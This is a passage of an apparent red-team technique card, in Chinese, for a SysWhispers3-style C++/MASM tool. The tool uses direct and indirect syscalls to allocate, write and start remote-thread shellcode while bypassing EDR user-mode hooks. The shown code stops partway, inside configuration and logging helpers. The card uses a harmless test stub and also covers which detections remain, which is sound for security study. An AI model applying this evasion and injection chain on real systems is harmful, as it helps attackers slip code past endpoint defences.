# SysWhispers3 直接/间接系统调用（R-C2X-33）
语言/运行时：C++17（MSVC 19.3x x64）+ MASM x64（ml64，NASM 语义等价） ｜ 平台与架构：Windows 10/11 x64（AMD64，不含 WOW64/ARM64） ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 x64 工具集，含 ml64）；SysWhispers3 `31cfc93c9466b52ae79d60925b0b5e0a1f653b88`（Apache-2.0，仅机制核对与相对链接引用） ｜ 前提与权限：仅已授权隔离靶场、自有测试虚拟机与自建测试进程；自备无害 shellcode 桩；注入端与目标同为 AMD64，非 PPL/受保护进程；对目标具备 `PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ | PROCESS_QUERY_INFORMATION`（`0x43A`）；SSN 必须按目标 build 从版本表注入 ｜ 动作：编译期注入 `<SSN>` 生成 MASM 桩 → 四层配置解析与护栏 → 直接模式在本模块 `.text` 执行 `syscall`，间接模式 `jmp` 到 `ntdll!Nt*` 内 `syscall; ret` → 依次 `NtAllocateVirtualMemory`、`NtWriteVirtualMemory`、`NtCreateThreadEx` → NTSTATUS 判读、限时等待、释放远程页与关句柄 ｜ 占位符：`<CONFIG_FILE>`、`<LOG_LEVEL>`、`<TARGET_PID>`、`<SHELLCODE_FILE>`、`<SSN>`（编译期注入） ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-33 的完整可编译 C++17 + MASM x64 实现，源文件分别保存为 `sw3card.cpp` 与 `sw3stubs.asm`（UTF-8 无 BOM）。它按 SysWhispers3 的 `embedded`（直接）与 `jumper`（间接）两条思路给出手写汇编桩：两条路径的 SSN 都由构建命令注入，不读 `ntdll` 桩内 `mov eax, imm`、不改 `ntdll` 内存；直接模式在自有 `.text` 里执行 `syscall`，间接模式解析 `ntdll!Nt*` 目标桩内的 `0F 05 C3`（`syscall; ret`）后以 `jmp` 跳入。两条路径均依次调用 `NtAllocateVirtualMemory`、`NtWriteVirtualMemory`、`NtCreateThreadEx` 完成一次注入，用于对照「桩入口 inline hook 是否命中」「调用栈与返回 RIP 落在何处」「内核回调与 ETW-TI 是否仍可见」。

只在已授权隔离靶场、自有测试虚拟机或自建测试进程使用；shellcode 仅自备无害测试桩，例如 3 字节 `31 C0 C3`（`xor eax,eax; ret`），远程线程立即返回、退出码 0，不产生文件、网络、进程或持久化行为。不提供真实规避部署流程、真实 C2 地址、下载器、凭据、密钥或第三方 EDR 拆解步骤，不提交 `.obj`/`.exe` 与桩二进制。本卡不复制 SysWhispers3 上游生成器 `syswhispers.py` 与 `data/base.c` 原文，也不实现 `egg_hunter` 与 `jumper_randomized`；SSN 排序原理、四种恢复方式与 `SC_Address` 邻居扫描见库内 [机制与源码拆解](../../../../终端检测机制深挖/直接与间接系统调用/机制与源码拆解.md) 第 4.2、4.7 节和 [SysWhispers3 关键代码注释](../../../../终端检测机制深挖/直接与间接系统调用/拆解注释/SysWhispers3-恢复方式与SC_Address注释.md)，上游归档见 [SysWhispers3 README](../../../../终端检测机制深挖/直接与间接系统调用/上游原文/SysWhispers3/README.md)。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并，日志写到 `stderr`，退出码 0–4，错误短码取 D02 第 5.2 节。卡头、代码单元与收尾四节按 [数据契约](../../../../../../项目文档/数据契约.md)「代码卡」一节，写法与注释按 [写作规范](../../../../../../项目文档/写作规范.md)。本卡证据状态为 `文档核对`：仅静态撰写与条文核对，未在 Windows 上编译、运行或采集事件。

### 调用链关键约定与易错点

1. **x64 syscall 调用约定与栈布局**。`syscall` 是用户态可执行指令，CPU 把下一条指令地址写入 `rcx`、把 `rflags` 写入 `r11`，并从 `IA32_LSTAR` 装入 `nt!KiSystemCall64`；因此第 1 个参数必须从 `rcx` 挪到 `r10`，系统调用号写入 `eax`，返回值 `NTSTATUS` 在 `rax` 返回（`eax` 低 32 位），`rcx`/`r11` 在返回后不可用。Windows x64 下前 4 个参数走 `rcx`/`rdx`/`r8`/`r9`，调用方预留 32 字节阴影区，第 5 个参数起在 `[rsp+0x28]`、`[rsp+0x30]`……（以进入被调函数瞬间的 `rsp` 为准）。本卡汇编桩不修改 `rsp`：进入桩时 `[rsp]` 是调用方 `call` 的返回地址、`[rsp+0x28]` 是第 5 个参数，与内核从用户栈读取栈参数的位置完全一致。**易错点**：若像 SysWhispers3 生成桩那样为调用 `SW3_GetSyscallNumber` 而 `sub rsp, 28h`，必须在 `syscall` 之前 `add rsp, 28h` 还原，否则 `[rsp+0x28]` 会错位成第 9 个参数，导致 `STATUS_INVALID_PARAMETER` 或内核解引用错误；构造 `NtCreateThreadEx` 的 11 个参数时，第 5–11 个参数依次占 `[rsp+0x28]` 到 `[rsp+0x58]`，任何参数宽度写成 4 字节 `DWORD` 都会破坏后续栈槽对齐。细节见 [机制与源码拆解](../../../../终端检测机制深挖/直接与间接系统调用/机制与源码拆解.md) 第 1.1、1.2 节。

2. **SSN 与系统版本对应，禁止硬编码单一值**。SSN 是 `KiServiceTable` 的下标，随 `ntoskrnl.exe` 服务例程地址排序增删而漂移：库内 [机制与源码拆解](../../../../终端检测机制深挖/直接与间接系统调用/机制与源码拆解.md) 第 3 节版本表显示 `NtCreateThreadEx` 从 Windows 7 的 165 漂移到 Windows 10 2004/20H2/21H1 的 193，`NtAllocateVirtualMemory` 与 `NtWriteVirtualMemory` 也在 XP→Win10 之间多次变化；该表止于 Windows 10 21H1，**Windows 11 各 build 的值尚未入库**。因此本卡在 `sw3stubs.asm` 中只保留 `<SSN>` 宏注入位与 `0xFFFFFFFF` 未注入哨兵：构建时由 `/DSSN_NTALLOCATEVIRTUALMEMORY=<SSN>`、`/DSSN_NTWRITEVIRTUALMEMORY=<SSN>`、`/DSSN_NTCREATETHREADEX=<SSN>` 分别填入目标 build 已核对的三个值，MASM 导出同名的哨兵/实值常量供 C++ 启动校验；未注入或越界直接退出 3（`E_VERIFY`），不进入任何调用。也可以改用运行期版本表或 ntdll `Zw*` 地址排序法动态求号（[SysWhispers3 关键代码注释](../../../../终端检测机制深挖/直接与间接系统调用/拆解注释/SysWhispers3-恢复方式与SC_Address注释.md) 第 4 节；独立实现见同目录 R-C2X-34 `SSN解析.md`），本卡为保持汇编桩形态与上游一致，不在 C++ 侧复制 `base.c` 的排序实现。用错 SSN 的后果不是单纯失败：错误号可能命中另一个真实服务，轻则返回 `STATUS_INVALID_PARAMETER`（`0xC000000D`）、`STATUS_INVALID_HANDLE`（`0xC0000008`）、`STATUS_ACCESS_VIOLATION`（`0xC0000005`），重则内核解引用坏参数导致系统崩溃。

3. **直接与间接的差别**。直接模式对应 SysWhispers3 `embedded`：桩内 `mov r10, rcx; mov eax, <SSN>; syscall; ret`，`syscall` 的 RIP 位于本模块 `.text`，内核返回 RIP 也在本模块 `.text`，`[rsp]` 是调用方 `call SW3_Nt*` 的下一条指令。间接模式对应 `jumper`：桩内 `mov r10, rcx; mov eax, <SSN>; jmp r11`，`r11` 是 C++ 从 `ntdll!Nt*` 目标桩内找到的 `0F 05 C3` 地址，`jmp` 不压栈，因此 `syscall` 时 RIP 在 ntdll、内核返回 RIP 在 ntdll、`[rsp]` 仍是调用方返回地址，单看返回 RIP 与栈顶与正常调用 ntdll 接近。本卡只取**目标桩自身**的 `syscall; ret`（并记录该桩入口是 `4C 8B D1 B8` 干净态还是 `E9` 被挂钩态），不像 `jumper_randomized` / RecycledGate 借用邻居桩，避免「RIP 所在桩的 `mov eax, imm` 与当前 `eax` 不一致」这一破绽。上游 `SC_Address` 的 `±0x20×512` 邻居扫描前提与限制见 [SysWhispers3 关键代码注释](../../../../终端检测机制深挖/直接与间接系统调用/拆解注释/SysWhispers3-恢复方式与SC_Address注释.md) 第 3 节；本卡在找不到 `0F 05 C3` 或 `ntdll` 不在 System32 时拒绝执行（退出 3）。**易错点**：Windows x64 的 `Nt*` 原型没有空余寄存器传 gate 地址，本卡用单一全局 `SW3_GateAddress` 在每次调用前赋值，因此**仅允许单线程调用**；多线程交错会跳错 gate（这与上游全局 `wSystemCall` 的线程安全缺陷同源）。

4. **为什么间接方式可绕过部分用户态 inline hook，但 EDR 内核回调仍可见**。EDR 在 `ntdll!Nt*` 入口写 `E9`/`FF 25` 等 inline hook 时，通常只覆盖桩前 5–12 字节；间接模式以 `jmp r11` 跳到目标桩 `+0x8`/`+0x12` 的 `syscall; ret`，入口 hook 不执行，因此基于桩入口的用户态 API 调用记录、参数检查与拦截会缺失；直接模式则连 ntdll 桩都不经过。两者都不改变内核路径：`syscall` 进入 `KiSystemCall64`，`PreviousMode` 仍置为 `UserMode`，句柄表、对象 DACL、完整性级别与令牌检查照常执行，直接 syscall 不会取得更高权限。内核回调（`PsSetCreateProcessNotifyRoutineEx`、线程/映像回调、`ObRegisterCallbacks`、文件微过滤）、内核 ETW-TI（`Microsoft-Windows-Threat-Intelligence`）、InstrumentationCallback 与内存扫描都不依赖桩入口，仍可看到分配、写入、跨进程访问与线程创建；若 EDR 把 hook 覆盖到 `syscall` 指令本身，间接方式的 gate 校验或执行同样会失败。用户态预校验层被绕过后，非法参数直接以 `NTSTATUS` 返回，而不是 Win32 `BOOL + GetLastError`。判据与盲区见 [检测映射](../../../../终端检测机制深挖/直接与间接系统调用/检测映射.md) 第 1、3、5 节。

5. **三条原生调用的签名与 NTSTATUS 判读**（均以 `NTSTATUS` 直接返回，`NT_SUCCESS(st)` 等价于有符号 `(int32_t)st >= 0`）：

| 原生调用 | Windows 10/11 x64 原型与参数个数 | 关键参数与标志 | 常见失败 NTSTATUS |
| --- | --- | --- | --- |
| `NtAllocateVirtualMemory` | 6 个：`(HANDLE ProcessHandle, PVOID* BaseAddress, ULONG_PTR ZeroBits, PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect)` | `BaseAddress` 传 `&base`（输入 `nullptr` 由系统选址，输出实际基址）；`ZeroBits=0`；`RegionSize` 传 `&size`（输入请求字节数，输出按页取整后的大小）；`AllocationType=MEM_COMMIT\|MEM_RESERVE`（`0x3000`）；`Protect=PAGE_EXECUTE_READWRITE`（`0x40`）。`BaseAddress`/`RegionSize` 都是指针，误传值会导致内核读非法地址 | `STATUS_ACCESS_DENIED` `0xC0000022`、`STATUS_CONFLICTING_ADDRESSES` `0xC0000018`、`STATUS_NO_MEMORY` `0xC0000017`、`STATUS_INVALID_PARAMETER` `0xC000000D`、`STATUS_INVALID_PAGE_PROTECTION` `0xC0000045` |
| `NtWriteVirtualMemory` | 5 个：`(HANDLE ProcessHandle, PVOID BaseAddress, PVOID Buffer, SIZE_T NumberOfBytesToWrite, PSIZE_T NumberOfBytesWritten)` | `BaseAddress` 用分配返回的 `base`；`Buffer` 为本地自备桩；`NumberOfBytesWritten` 传入以核对短写，成功时也须验证 `written == payload.size()`；零字节写入可能跳过句柄权限检查，故先校验载荷非空 | `STATUS_ACCESS_DENIED`、`STATUS_PARTIAL_COPY` `0x8000000D`（目标页不可写或进程已退出）、`STATUS_INVALID_HANDLE` `0xC0000008` |
| `NtCreateThreadEx` | 11 个：`(PHANDLE ThreadHandle, ACCESS_MASK DesiredAccess, PVOID ObjectAttributes, HANDLE ProcessHandle, PVOID StartRoutine, PVOID Argument, ULONG CreateFlags, SIZE_T ZeroBits, SIZE_T StackSize, SIZE_T MaximumStackSize, PVOID AttributeList)` | `DesiredAccess=THREAD_ALL_ACCESS`（`0x001FFFFF`）；`ObjectAttributes=nullptr`；`StartRoutine` 与 `Argument` 均传 `base`（x64 线程入口执行时 `rip=base`、`rcx=base`，桩须位置无关，用 `ret` 返回而非 `ExitProcess`）；`CreateFlags=0`；`ZeroBits/StackSize/MaximumStackSize/AttributeList=0/nullptr`（默认栈）。**易错点**：部分旧资料只给 10 个参数或把第 8–10 个写成 4 字节 `DWORD`，在 Win10/11 x64 上会导致第 11 个栈槽未初始化或栈参数错位 | `STATUS_ACCESS_DENIED`、`STATUS_INVALID_PARAMETER`、`STATUS_INVALID_HANDLE`、`STATUS_PROCESS_IS_TERMINATING` `0xC000010A` |

6. **CFG/CET/TCG 与不停机兼容说明**。本卡不改写 `ntdll`、不卸钩子、不停 EDR 服务，也不需要关闭系统缓解措施：CFG（Control Flow Guard）主要校验间接 `call` 目标，`syscall` 与 `jmp r11` 不在其校验范围内，本卡从 C++ 直接调用带外部链接的 MASM `PROC` 符号，不经过未受保护的函数指针表；CET（Control-flow Enforcement Technology）的 Shadow Stack 在 `ret` 时核对返回地址，本卡间接模式用 `jmp` 进入 ntdll 的 `syscall; ret`，`[rsp]` 与影子栈仍指向调用方 `call SW3_Nt*` 的下一条指令，不发生返回地址不匹配（若叠加 R-C2X-161 的栈帧伪造，Shadow Stack 开启时会触发 `#CP`，不在本卡范围）；TCG 在此按可信计算组硬件信任链（TPM 2.0、Secure Boot、Measured Boot 与 VBS/HVCI）理解，这些机制度量启动链并保护内核代码页，不校验用户态 `syscall` 指令或 SSN，因此无需停机或禁用。反向限制须照实记录：ACG（Arbitrary Code Guard）/ CIG（Code Integrity Guard）等策略禁止动态可执行分配时，`NtAllocateVirtualMemory` 请求 `PAGE_EXECUTE_READWRITE` 会返回 `STATUS_ACCESS_DENIED`（退出 4），本卡不提供改走 RW→RX 的第二条路径（那需要第 4 个 `NtProtectVirtualMemory` 桩与 SSN）；`win32k.sys` 的 `NtUser*`/`NtGdi*` 不在 `KiServiceTable` 内，也不适用本卡。TCG 在清单中的具体指向若另有所指，属**写卡时回填**。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项；`<SSN>` 是编译期构建占位符，不作为源码常量出现：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为扁平对象 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` 日志过滤级别，低于该级别不写 |
| `<TARGET_PID>` | uint32，默认 `1234`；十进制正整数，避开 PID 4 等系统进程 | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT` | `--pid` | 自建靶场测试进程 PID；0、4、当前进程、系统关键映像名与 PPL/受保护进程被拒绝 |
| `<SHELLCODE_FILE>` | path，默认 `./payload/shellcode.bin`；原始字节文件 1 B–16 MiB，路径 ≤260 字符 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode` | 自备无害测试桩文件，读取后校验长度与短读 |
| `<SSN>` | 构建期宏，无默认值（MASM 默认导出 `0xFFFFFFFF` 哨兵，启动即拒绝） | — | — | `SSN_NTALLOCATEVIRTUALMEMORY`、`SSN_NTWRITEVIRTUALMEMORY`、`SSN_NTCREATETHREADEX`（ml64 `/D` 注入） | — | 按目标 Windows build 版本表分别填入三个 SSN，不硬编码单一值 |

本卡自有程序选项（不是 D02 占位符，只从命令行读取）：`--mode direct|indirect`（默认 `direct`）、`--wait-ms 100..600000`（默认 `5000`，等待远线程结束的毫秒数，不用 `INFINITE`）、`--selftest`（只合并配置、校验 SSN 哨兵与桩文件、只读解析三个 `ntdll` gate，不打开进程、不分配内存、不建线程）、`--help`（打印用法退出 0）。

合并顺序：命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏。默认配置文件不存在时跳过文件层；显式 `--config` 或 `CSKF_CONFIG` 指向的文件不存在/不可读退出 1（`E_ARG`）；JSON 语法错误、BOM、非 UTF-8、重复键、嵌套对象/数组、顶层非对象、超 1 MiB、尾随内容退出 3（`E_JSON`）；字段类型不符退出 3（`E_VERIFY`）；环境变量数字解析失败退出 3（`E_VERIFY`）；未知字段忽略并只记一次计数告警，不打印字段名与值。

隔离靶场 `cskf.json` 示例（仅本卡字段）：

```json
{
  "target_pid": 1234,
  "shellcode_file": "./payload/shellcode.bin",
  "log_level": "INFO",
  "wait_ms": 5000
}
```
条件：仅在隔离靶场的临时目录使用；`target_pid` 换为自建测试进程的实际 PID，`shellcode_file` 指向自备无害测试桩；不含真实令牌、凭据与主机信息，测试后删除，不提交入库。
检测/噪声：读取配置本身不产生目标侧改动；`config.loaded` 只记 PID、桩路径、模式、超时与日志级别，不打印配置原文与载荷内容。

日志字段按 D02 第 4 节编写到 `stderr`，JSON Lines：每行一个完整 JSON 对象，UTF-8 无 BOM，行尾 `\n`，单条 ≤4 KiB。固定字段 `ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`、`component`（固定 `sw3card`）、`event`、`session_id`（固定空串）、`task_id`（固定空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`bytes`（桩读取与远程写入字节数）、`duration_ms`（非负整数）。事件名：`config.load`、`config.loaded`、`config.unknown`、`fatal`、`selftest.begin`、`selftest.ok`、`ssn.reject`、`payload.load`、`payload.loaded`、`gate.resolved`、`gate.reject`、`protection.ok`、`protection.reject`、`openprocess.ok`、`openprocess.fail`、`target.reject`、`arch.ok`、`arch.fail`、`alloc.ok`、`alloc.fail`、`write.ok`、`write.fail`、`thread.created`、`thread.create_fail`、`thread.wait`、`thread.exited`、`thread.exit_abnormal`、`thread.timeout`、`cleanup.freed`、`cleanup.skip`。

一条虚构的成功流程日志示例（时间戳、PID、RVA 与字节数为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-22T08:00:00.124Z","level":"INFO","component":"sw3card","event":"payload.loaded","session_id":"","task_id":"","rc":0,"msg":"stub loaded: head=31C0C3","bytes":3}
{"ts":"2026-12-22T08:00:00.125Z","level":"INFO","component":"sw3card","event":"gate.resolved","session_id":"","task_id":"","rc":0,"msg":"api=NtAllocateVirtualMemory rva=0x... offset=0x12 entry=clean"}
{"ts":"2026-12-22T08:00:00.126Z","level":"INFO","component":"sw3card","event":"alloc.ok","session_id":"","task_id":"","rc":0,"msg":"NtAllocateVirtualMemory: ntstatus=0x00000000 region_size=4096 protect=0x40"}
{"ts":"2026-12-22T08:00:00.127Z","level":"INFO","component":"sw3card","event":"write.ok","session_id":"","task_id":"","rc":0,"msg":"NtWriteVirtualMemory: ntstatus=0x00000000 written=3","bytes":3}
{"ts":"2026-12-22T08:00:00.128Z","level":"INFO","component":"sw3card","event":"thread.created","session_id":"","task_id":"","rc":0,"msg":"NtCreateThreadEx: ntstatus=0x00000000 create_flags=0x0"}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；可用 `jq -c . sw3card.jsonl >/dev/null` 校验每行格式。
检测/噪声：日志是本程序自产记录，不是系统遥测；不打印绝对地址、完整载荷与配置原文。

退出码与错误短码按 D02 第 5 节（本卡不产生网络请求，退出码 2 用于非权限类内部/超时失败）：

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 通过；三条原生调用成功且远线程在超时前以退出码 0 结束；资源清理完成 |
| 1 | `E_ARG` | 未知参数或缺值、`--pid`/`--wait-ms`/`--mode`/`--log-level` 非法、显式 `--config` 不存在或不可读、`<TARGET_PID>` 为 0/4/当前进程、`<SHELLCODE_FILE>` 路径为空或超 260 字符 |
| 2 | `E_INTERNAL` / `E_TIMEOUT` | `OpenProcess` 非权限错误、`IsWow64Process2` 失败、DLL/API 查询异常、三条原生调用返回非权限类负 NTSTATUS（如 `STATUS_NO_MEMORY`、`STATUS_CONFLICTING_ADDRESSES`、`STATUS_PROCESS_IS_TERMINATING`）、等待远线程超时（`E_TIMEOUT`，保留远程页不释放，由停止自建测试进程兜底） |
| 3 | `E_JSON` / `E_VERIFY` / `E_NOT_FOUND` | JSON 语法错误/BOM/非 UTF-8/重复键/嵌套/超 1 MiB/尾随内容（`E_JSON`）；JSON 字段类型不符、环境变量数字解析失败、SSN 哨兵未注入或越界、非 AMD64 架构、PPL/受保护进程、系统关键映像名、`ntdll` 不在 System32、未找到 `0F 05 C3`、载荷为空或超 16 MiB、短写、远线程退出码非 0 (`E_VERIFY`)；`--selftest` 所需桩文件不存在 (`E_NOT_FOUND`) |
| 4 | `E_PERM` | `OpenProcess` 返回 `ERROR_ACCESS_DENIED`；任一原生调用返回 `STATUS_ACCESS_DENIED`（`0xC0000022`，含 ACG/CIG 阻止可执行分配的场景） |

下面给出完整自包含的 C++17 主程序与 MASM x64 汇编桩（两个源文件），覆盖 `<SSN>` 编译期注入、四层占位符解析、直接/间接双模式、三条原生调用与 NTSTATUS 判读、线程等待与资源清理。
```cpp
// sw3card.cpp — R-C2X-33：SysWhispers3 直接/间接系统调用（仅隔离靶场自备无害桩）
// 输入：<TARGET_PID> 自建测试进程、<SHELLCODE_FILE> 自备无害桩（1 B–16 MiB）、
//       <CONFIG_FILE> 可选 JSON、<LOG_LEVEL>；<SSN> 由 ml64 /D 注入 sw3stubs.asm。
// 依赖：Windows SDK 10.0.22621 + MSVC 19.3x x64；链接 kernel32.lib 与 sw3stubs.obj。
// 输出：stderr JSON Lines（D02 第 4 节）+ 进程退出码 0–4；不写真实地址、凭据与密钥。
// 边界：不针对系统关键进程、PPL/受保护进程、第三方进程或生产主机；不改写 ntdll。
#include <windows.h>
#include <algorithm>
#include <cctype>
#include <cwctype>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <ctime>
#include <fstream>
#include <iterator>
#include <map>
#include <string>
#include <vector>
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT 1234
#endif
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/shellcode.bin"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_WAIT_MS_DEFAULT
#define CSKF_WAIT_MS_DEFAULT 5000
#endif
namespace {
// MASM 导出的 SSN 实值（/DSSN_*=<SSN> 注入），未注入时为 0xFFFFFFFF 哨兵。
extern "C" {
extern const DWORD SW3_SsnNtAllocateVirtualMemory;
extern const DWORD SW3_SsnNtWriteVirtualMemory;
extern const DWORD SW3_SsnNtCreateThreadEx;
extern QWORD SW3_GateAddress;  // 间接模式目标桩内 syscall;ret（单线程全局槽）
// 直接模式桩：syscall 位于本模块 .text，入口栈与 ntdll 原生桩一致。
NTSTATUS NTAPI SW3_NtAllocateVirtualMemory(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
NTSTATUS NTAPI SW3_NtWriteVirtualMemory(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
NTSTATUS NTAPI SW3_NtCreateThreadEx(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID,
                                    ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
// 间接模式桩：jmp 到 SW3_GateAddress（不压栈），保留调用方返回地址与栈参数。
NTSTATUS NTAPI SW3_NtAllocateVirtualMemory_Indirect(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
NTSTATUS NTAPI SW3_NtWriteVirtualMemory_Indirect(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
NTSTATUS NTAPI SW3_NtCreateThreadEx_Indirect(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID,
                                             ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
}
constexpr DWORD kInvalidSsn = 0xFFFFFFFFu, kSsnUpperBound = 0x1000u;  // 哨兵与 x64 服务数上界
constexpr DWORD kProcAccess = PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION |
                              PROCESS_VM_WRITE | PROCESS_VM_READ | PROCESS_QUERY_INFORMATION;  // 0x43A
constexpr DWORD kThrAllAccess = 0x001FFFFFu, kProcessProtectionInformation = 0x3D;
constexpr size_t kMaxConfigBytes = 1024u * 1024u, kMaxPayloadBytes = 16u * 1024u * 1024u;
constexpr size_t kMaxPathChars = 260u;
constexpr const char* kComponent = "sw3card";
std::string g_log_level = "INFO";
int g_unknown_warned = 0;
int level_rank(const std::string& s) {
    if (s == "DEBUG") return 0;
    if (s == "INFO") return 1;
    return (s == "WARN") ? 2 : (s == "ERROR") ? 3 : -1;
}
std::string json_escape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c == '\n') out += "\\n";
        else if (c == '\r') out += "\\r";
        else if (c == '\t') out += "\\t";
        else if (c < 0x20) {
            char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", unsigned(c)); out += b;
        } else out += static_cast<char>(c);
    }
    return out;
}
// D02 第 4 节：固定字段每行必出；可选字段不适用时省略，不写 null。
void emit_log(const char* level, const char* event, int rc, const std::string& msg,
              const std::string& err = "", int bytes = -1, int64_t duration_ms = -1) {
    if (level_rank(level) < 0 || level_rank(level) < level_rank(g_log_level)) return;
    FILETIME ft{}; GetSystemTimePreciseAsFileTime(&ft);
    const uint64_t ticks = (uint64_t(ft.dwHighDateTime) << 32) | ft.dwLowDateTime;
    const uint64_t ms = (ticks - 116444736000000000ULL) / 10000ULL;  // FILETIME→Unix 毫秒
    struct tm utc{}; const time_t sec = static_cast<time_t>(ms / 1000ULL);
    gmtime_s(&utc, &sec);
    char ts[32];
    std::snprintf(ts, sizeof(ts), "%04d-%02d-%02dT%02d:%02d:%02d.%03uZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday,
                  utc.tm_hour, utc.tm_min, utc.tm_sec, static_cast<unsigned>(ms % 1000ULL));
    std::string line = "{\"ts\":\"" + std::string(ts) + "\",\"level\":\"" + level +
        "\",\"component\":\"" + kComponent + "\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + json_escape(msg.substr(0, 256)) + "\"";
    if (!err.empty()) line += ",\"err\":\"" + json_escape(err.substr(0, 256)) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    if (duration_ms >= 0) line += ",\"duration_ms\":" + std::to_string(duration_ms);
    line += "}\n";
    std::fwrite(line.data(), 1, line.size(), stderr);
    std::fflush(stderr);
}
std::string err_code(const char* code, const std::string& detail) {
    return std::string(code) + ": " + detail;
}
bool utf8_to_wide(const std::string& s, std::wstring& out) {
    if (s.empty()) { out.clear(); return true; }
    const int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS,
                                      s.data(), static_cast<int>(s.size()), nullptr, 0);
    if (n <= 0) return false;
    out.assign(static_cast<size_t>(n), L'\0');
    if (MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(),
                            static_cast<int>(s.size()), &out[0], n) != n) { out.clear(); return false; }
    return true;
}
bool wide_to_utf8(const std::wstring& s, std::string& out) {
    if (s.empty()) { out.clear(); return true; }
    const int n = WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS,
                                      s.data(), static_cast<int>(s.size()), nullptr, 0, nullptr, nullptr);
    if (n <= 0) return false;
    out.assign(static_cast<size_t>(n), '\0');
    if (WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS, s.data(),
                            static_cast<int>(s.size()), &out[0], n, nullptr, nullptr) != n) {
        out.clear(); return false;
    }
    return true;
}
std::string get_env_u8(const char* name) {
    std::string u8;
    if (!name || !*name) return u8;
    const char* v = std::getenv(name);
    if (!v || !*v) return u8;
    // Windows ANSI 环境变量经 CP_ACP 读入，统一转 UTF-8 后校验与转换。
    const std::string a = v;
    const int n = MultiByteToWideChar(CP_ACP, 0, a.data(), static_cast<int>(a.size()), nullptr, 0);
    if (n > 0) {
        std::wstring w(static_cast<size_t>(n), L'\0');
        if (MultiByteToWideChar(CP_ACP, 0, a.data(), static_cast<int>(a.size()), &w[0], n) == n)
            wide_to_utf8(w, u8);
    }
    return u8;
}
bool valid_utf8(const std::string& s) {
    for (size_t i = 0; i < s.size();) {
        const unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }
        size_t need = 0; uint32_t cp = 0;
        if ((c & 0xE0) == 0xC0) { need = 1; cp = c & 0x1Fu; }
        else if ((c & 0xF0) == 0xE0) { need = 2; cp = c & 0x0Fu; }
        else if ((c & 0xF8) == 0xF0) { need = 3; cp = c & 0x07u; }
        else return false;
        if (i + need >= s.size()) return false;
        for (size_t k = 1; k <= need; ++k) {
            const unsigned char d = static_cast<unsigned char>(s[i + k]);
            if ((d & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (d & 0x3Fu);
        }
        if ((need == 1 && cp < 0x80) || (need == 2 && cp < 0x800) ||
            (need == 3 && cp < 0x10000) || cp > 0x10FFFF ||
            (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += need + 1;
    }
    return true;
}
bool parse_json_string(const std::string& t, size_t& pos, std::string& out) {
    if (pos >= t.size() || t[pos++] != '"') return false;
    out.clear();
    while (pos < t.size()) {
        const char c = t[pos++];
        if (c == '"') return true;
        if (static_cast<unsigned char>(c) < 0x20) return false;
